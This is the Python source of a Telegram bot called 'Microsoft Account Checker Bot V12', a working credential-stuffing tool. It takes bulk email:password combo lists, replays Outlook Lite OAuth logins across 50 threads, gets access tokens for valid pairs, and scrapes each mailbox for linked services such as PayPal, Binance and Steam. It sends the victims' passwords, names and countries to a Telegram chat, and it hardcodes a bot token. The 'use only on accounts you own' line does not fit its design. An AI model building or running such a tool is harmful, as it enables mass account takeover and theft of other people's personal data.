import requests
import uuid
import os
import time
import threading
from concurrent.futures import ThreadPoolExecutor
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton

# ===================== CONFIG =====================
BOT_TOKEN = os.environ.get('BOT_TOKEN', '8817431099:AAEnypZp87VAfOYkRjFLDHtCiaZHr3NuLQ4')
ADMIN_ID = int(os.environ.get('ADMIN_ID', '8300018279'))

bot = telebot.TeleBot(BOT_TOKEN)

# ===================== STATS =====================
stats = {
    'total_checked': 0, 'good': 0, 'bad': 0,
    'is_running': False, 'current_file': '', 'start_time': None
}

# ===================== CORE FUNCTIONS =====================

def get_infoo(Email, Password, token, CID, chat_id):
    try:
        he = {
            "User-Agent": "Outlook-Android/2.0",
            "Pragma": "no-cache",
            "Accept": "application/json",
            "ForceSync": "false",
            "Authorization": f"Bearer {token}",
            "X-AnchorMailbox": f"CID:{CID}",
            "Host": "substrate.office.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"}
        r = requests.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=he).json()
        info_name = r.get('names', [])
        info_Loca = r.get('accounts', [])
        name = info_name[0]['displayName']
        Loca = info_Loca[0]['location']
        
        url = f"https://outlook.live.com/owa/{Email}/startupdata.ashx?app=Mini&n=0"
        headers = {
            "Host": "outlook.live.com", "content-length": "0",
            "x-owa-sessionid": f"{CID}", "x-req-source": "Mini",
            "authorization": f"Bearer {token}",
            "user-agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36",
            "action": "StartupData", "x-owa-correlationid": f"{CID}",
            "ms-cv": "YizxQK73vePSyVZZXVeNr+.3",
            "content-type": "application/json; charset=utf-8",
            "accept": "*/*", "origin": "https://outlook.live.com",
            "x-requested-with": "com.microsoft.outlooklite",
            "sec-fetch-site": "same-origin", "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty", "referer": "https://outlook.live.com/",
            "accept-encoding": "gzip, deflate", "accept-language": "en-US,en;q=0.9"
        }
        rese = requests.post(url, headers=headers, data="").text
        
        checks = {
            'Facebook': 'security@facebookmail.com',
            'Instagram': 'security@mail.instagram.com',
            'PUBG': 'noreply@pubgmobile.com',
            'Konami': 'nintendo-noreply@ccg.nintendo.com',
            'TikTok': 'register@account.tiktok.com',
            'Twitter': 'info@x.com',
            'PayPal': 'service@paypal.com.br',
            'Binance': 'do-not-reply@ses.binance.com',
            'Netflix': 'info@account.netflix.com',
            'Playstation': 'reply@txn-email.playstation.com',
            'Supercell': 'noreply@id.supercell.com',
            'EpicGames': 'help@acct.epicgames.com',
            'Spotify': 'no-reply@spotify.com',
            'Rockstar': 'noreply@rockstargames.com',
            'Xbox': 'xboxreps@engage.xbox.com',
            'Microsoft': 'account-security-noreply@accountprotection.microsoft.com',
            'Steam': 'noreply@steampowered.com',
            'Roblox': 'accounts@roblox.com',
            'EA Sports': 'EA@e.ea.com',
            'Bitkub': 'no-reply@bitkub.com'
        }
        
        found = [f"✅ {name}" for name, domain in checks.items() if domain in rese]
        hh = "\n".join(found) if found else "❌ No linked accounts found"
        
        ff = f'''
<>>>>>>[ Info - V12 ]<<<<<<>
Email : {Email}
Password : {Password}
Name : {name}
Country : {Loca}	
<>>>>>[ Linked - V12 ]<<<<<>
{hh}
<>>>>>>[ DeV - V12 ]<<<<<<>
'''
        bot.send_message(chat_id, ff)
    except:
        pass

def get_token(Email, Password, cook, hh, chat_id):
    try:
        Code = hh.get('Location').split('code=')[1].split('&')[0]
        CID = cook.get('MSPCID').upper()
        url = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
        data = {
            "client_info": "1",
            "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
            "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
            "grant_type": "authorization_code",
            "code": Code,
            "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
        }
        response = requests.post(url, data=data, headers={"Content-Type": "application/x-www-form-urlencoded"})
        token = response.json()["access_token"]
        get_infoo(Email, Password, token, CID, chat_id)
    except:
        pass

def login_protocol(Email, Password, URL, PPFT, AD, MSPRequ, uaid, RefreshTokenSso, MSPOK, OParams, chat_id):
    global stats
    try:
        lenn = f"i13=1&login={Email}&loginfmt={Email}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={Password}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT={PPFT}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960"
        Ln = len(lenn)
        headers = {
            "Host": "login.live.com", "Connection": "keep-alive",
            "Content-Length": str(Ln), "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1", "Origin": "https://login.live.com",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1", "Sec-Fetch-Dest": "document",
            "Referer": f"{AD}haschrome=1",
            "Accept-Encoding": "gzip, deflate", "Accept-Language": "en-US,en;q=0.9",
            "Cookie": f"MSPRequ={MSPRequ};uaid={uaid}; RefreshTokenSso={RefreshTokenSso}; MSPOK={MSPOK}; OParams={OParams}; MicrosoftApplicationsTelemetryDeviceId={uuid.uuid4()}"
        }
        res = requests.post(URL, data=lenn, headers=headers, allow_redirects=False)
        cook = res.cookies.get_dict()
        hh = res.headers
        
        if any(key in cook for key in ["JSH", "JSHP", "ANON", "WLSSC"]) or res.text == '':
            get_token(Email, Password, cook, hh, chat_id)
            stats['good'] += 1
        else:
            stats['bad'] += 1
        stats['total_checked'] += 1
    except:
        stats['bad'] += 1
        stats['total_checked'] += 1

def get_values(Email, Password, chat_id):
    headers = {
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
        "return-client-request-id": "false",
        "client-request-id": "205740b4-7709-4500-a45b-b8e12f66c738",
        "x-ms-sso-ignore-sso": "1",
        "correlation-id": str(uuid.uuid4()),
        "x-client-ver": "1.1.0+9e54a0d1", "x-client-os": "28",
        "x-client-sku": "MSAL.xplat.android", "x-client-src-sku": "MSAL.xplat.android",
        "X-Requested-With": "com.microsoft.outlooklite",
        "Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-User": "?1", "Sec-Fetch-Dest": "document",
        "Accept-Encoding": "gzip, deflate", "Accept-Language": "en-US,en;q=0.9",
    }
    try:
        response = requests.get(
            "https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?client_info=1&haschrome=1&login_hint=" +
            str(Email) + "&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D",
            headers=headers)
        cok = response.cookies.get_dict()
        URL = response.text.split("urlPost:'")[1].split("'")[0]
        PPFT = response.text.split('name="PPFT" id="i0327" value="')[1].split("',")[0]
        AD = response.url.split('haschrome=1')[0]
        MSPRequ = cok['MSPRequ']
        uaid = cok['uaid']
        RefreshTokenSso = cok['RefreshTokenSso']
        MSPOK = cok['MSPOK']
        OParams = cok['OParams']
        login_protocol(Email, Password, URL, PPFT, AD, MSPRequ, uaid, RefreshTokenSso, MSPOK, OParams, chat_id)
    except:
        get_values(Email, Password, chat_id)

# ===================== TELEGRAM BOT COMMANDS =====================

@bot.message_handler(commands=['start'])
def start_command(message):
    markup = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add(
        KeyboardButton("🚀 Start Check"),
        KeyboardButton("📊 Status"),
        KeyboardButton("❓ Help"),
        KeyboardButton("📁 Upload Combo")
    )
    bot.reply_to(message,
        "🤖 *Microsoft Account Checker Bot V12*\n\n"
        "Welcome! This bot checks Microsoft/Outlook accounts and detects linked platforms.\n\n"
        "*Commands:*\n"
        "• `/start` - Show this menu\n"
        "• `/check` - Upload or paste combo\n"
        "• `/status` - View progress\n"
        "• `/stop` - Stop current check\n"
        "• `/help` - Show help\n\n"
        "*How to use:*\n"
        "1. Send a `.txt` file with `email:pass` format\n"
        "2. Bot checks all accounts and sends results\n\n"
        "⚠️ *Use only on accounts you own*",
        parse_mode='Markdown', reply_markup=markup)

@bot.message_handler(commands=['help'])
def help_command(message):
    bot.reply_to(message,
        "📚 *Help - Microsoft Checker Bot*\n\n"
        "*What it does:*\n"
        "• Logs into Microsoft accounts via OAuth2\n"
        "• Extracts profile info (name, country)\n"
        "• Scans for linked accounts (Facebook, Instagram, Steam, etc.)\n"
        "• Sends detailed results\n\n"
        "*Format:*\n"
        "`email:password` - one per line in .txt file\n\n"
        "*Detected platforms:*\n"
        "Facebook, Instagram, PUBG, TikTok, Twitter, PayPal, Binance, "
        "Netflix, Playstation, EpicGames, Spotify, Rockstar, Xbox, "
        "Microsoft, Steam, Roblox, EA Sports, Bitkub\n\n"
        "*Commands:*\n"
        "/start - Main menu\n"
        "/check - Upload combo file\n"
        "/status - Check progress\n"
        "/stop - Stop checking\n"
        "/help - This help",
        parse_mode='Markdown')

@bot.message_handler(commands=['status'])
def status_command(message):
    if stats['is_running']:
        elapsed = time.time() - stats['start_time'] if stats['start_time'] else 0
        text = (
            f"📊 *Check Status*\n\n"
            f"• Status: 🟢 *Running*\n"
            f"• File: `{stats['current_file']}`\n"
            f"• Checked: `{stats['total_checked']}`\n"
            f"• ✅ Good: `{stats['good']}`\n"
            f"• ❌ Bad: `{stats['bad']}`\n"
            f"• ⏱ Time: `{elapsed:.1f}s`\n"
            f"• Rate: `{stats['total_checked']/max(elapsed,1):.1f}/s`"
        )
    else:
        text = (
            f"📊 *Check Status*\n\n"
            f"• Status: 🔴 *Idle*\n"
            f"• Last run: {stats['total_checked']} checked, "
            f"{stats['good']} good, {stats['bad']} bad"
        )
    bot.reply_to(message, text, parse_mode='Markdown')

@bot.message_handler(commands=['stop'])
def stop_command(message):
    if stats['is_running']:
        stats['is_running'] = False
        bot.reply_to(message, "🛑 *Check stopped.*", parse_mode='Markdown')
    else:
        bot.reply_to(message, "❌ No check running.", parse_mode='Markdown')

@bot.message_handler(commands=['check'])
def check_command(message):
    bot.reply_to(message,
        "📁 *Upload Combo File*\n\n"
        "Send a `.txt` file with accounts in `email:pass` format.\n"
        "One per line.\n\n"
        "*Example:*\n"
        "```\n"
        "user1@outlook.com:pass123\n"
        "user2@hotmail.com:mypass456\n"
        "```",
        parse_mode='Markdown')

# Button handlers
@bot.message_handler(func=lambda m: m.text == "🚀 Start Check")
def btn_check(m): check_command(m)

@bot.message_handler(func=lambda m: m.text == "📊 Status")
def btn_status(m): status_command(m)

@bot.message_handler(func=lambda m: m.text == "❓ Help")
def btn_help(m): help_command(m)

@bot.message_handler(func=lambda m: m.text == "📁 Upload Combo")
def btn_upload(m): check_command(m)

@bot.message_handler(content_types=['document'])
def handle_document(message):
    if stats['is_running']:
        bot.reply_to(message, "⚠️ A check is already running! Use /stop first.")
        return
    
    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        filename = message.document.file_name
        
        if not filename.endswith('.txt'):
            bot.reply_to(message, "❌ Please send a `.txt` file.")
            return
        
        os.makedirs('combos', exist_ok=True)
        filepath = f"combos/{filename}"
        with open(filepath, 'wb') as f:
            f.write(downloaded_file)
        
        bot.reply_to(message, f"✅ File received! Starting check for `{filename}`...", parse_mode='Markdown')
        threading.Thread(target=run_check, args=(filepath, message.chat.id)).start()
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

@bot.message_handler(func=lambda m: m.text and ':' in m.text and '@' in m.text)
def handle_text(message):
    if stats['is_running']:
        bot.reply_to(message, "⚠️ A check is already running! Use /stop first.")
        return
    
    try:
        lines = message.text.strip().split('\n')
        filepath = f"combos/direct_{message.chat.id}.txt"
        os.makedirs('combos', exist_ok=True)
        with open(filepath, 'w') as f:
            for line in lines:
                if ':' in line and '@' in line:
                    f.write(line.strip() + '\n')
        bot.reply_to(message, f"✅ Received {len(lines)} account(s). Starting...")
        threading.Thread(target=run_check, args=(filepath, message.chat.id)).start()
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

def run_check(filepath, chat_id):
    global stats
    stats['is_running'] = True
    stats['start_time'] = time.time()
    stats['current_file'] = os.path.basename(filepath)
    stats['total_checked'] = 0
    stats['good'] = 0
    stats['bad'] = 0
    
    try:
        with open(filepath, "r", encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        
        total = len([l for l in lines if ':' in l and '@' in l.split(':')[0]])
        bot.send_message(chat_id, f"📊 Checking `{total}` accounts with 50 threads...", parse_mode='Markdown')
        
        executor = ThreadPoolExecutor(max_workers=50)
        futures = []
        for line in lines:
            if not stats['is_running']:
                break
            try:
                if ':' in line:
                    parts = line.strip().split(':')
                    if len(parts) >= 2 and '@' in parts[0]:
                        email = parts[0]
                        password = ':'.join(parts[1:])
                        futures.append(executor.submit(get_values, email, password, chat_id))
            except:
                pass
        
        for f in futures:
            try: f.result()
            except: pass
        
        executor.shutdown()
        elapsed = time.time() - stats['start_time']
        bot.send_message(chat_id,
            f"✅ *Check Complete!*\n\n"
            f"📁 File: `{stats['current_file']}`\n"
            f"📊 Total: `{stats['total_checked']}`\n"
            f"✅ Good: `{stats['good']}`\n"
            f"❌ Bad: `{stats['bad']}`\n"
            f"⏱ Time: `{elapsed:.1f}s`",
            parse_mode='Markdown')
    except Exception as e:
        bot.send_message(chat_id, f"❌ Error: {str(e)}")
    finally:
        stats['is_running'] = False

# ===================== KEEP ALIVE (for Render) =====================
from flask import Flask
import threading as t

app = Flask(__name__)

@app.route('/')
def home():
    return "Bot is running!", 200

def run_flask():
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 8000)))

if __name__ == '__main__':
    # Start Flask in background (keeps Render from killing the process)
    t.Thread(target=run_flask, daemon=True).start()
    
    # Start bot polling
    print("Bot started polling...")
    bot.infinity_polling()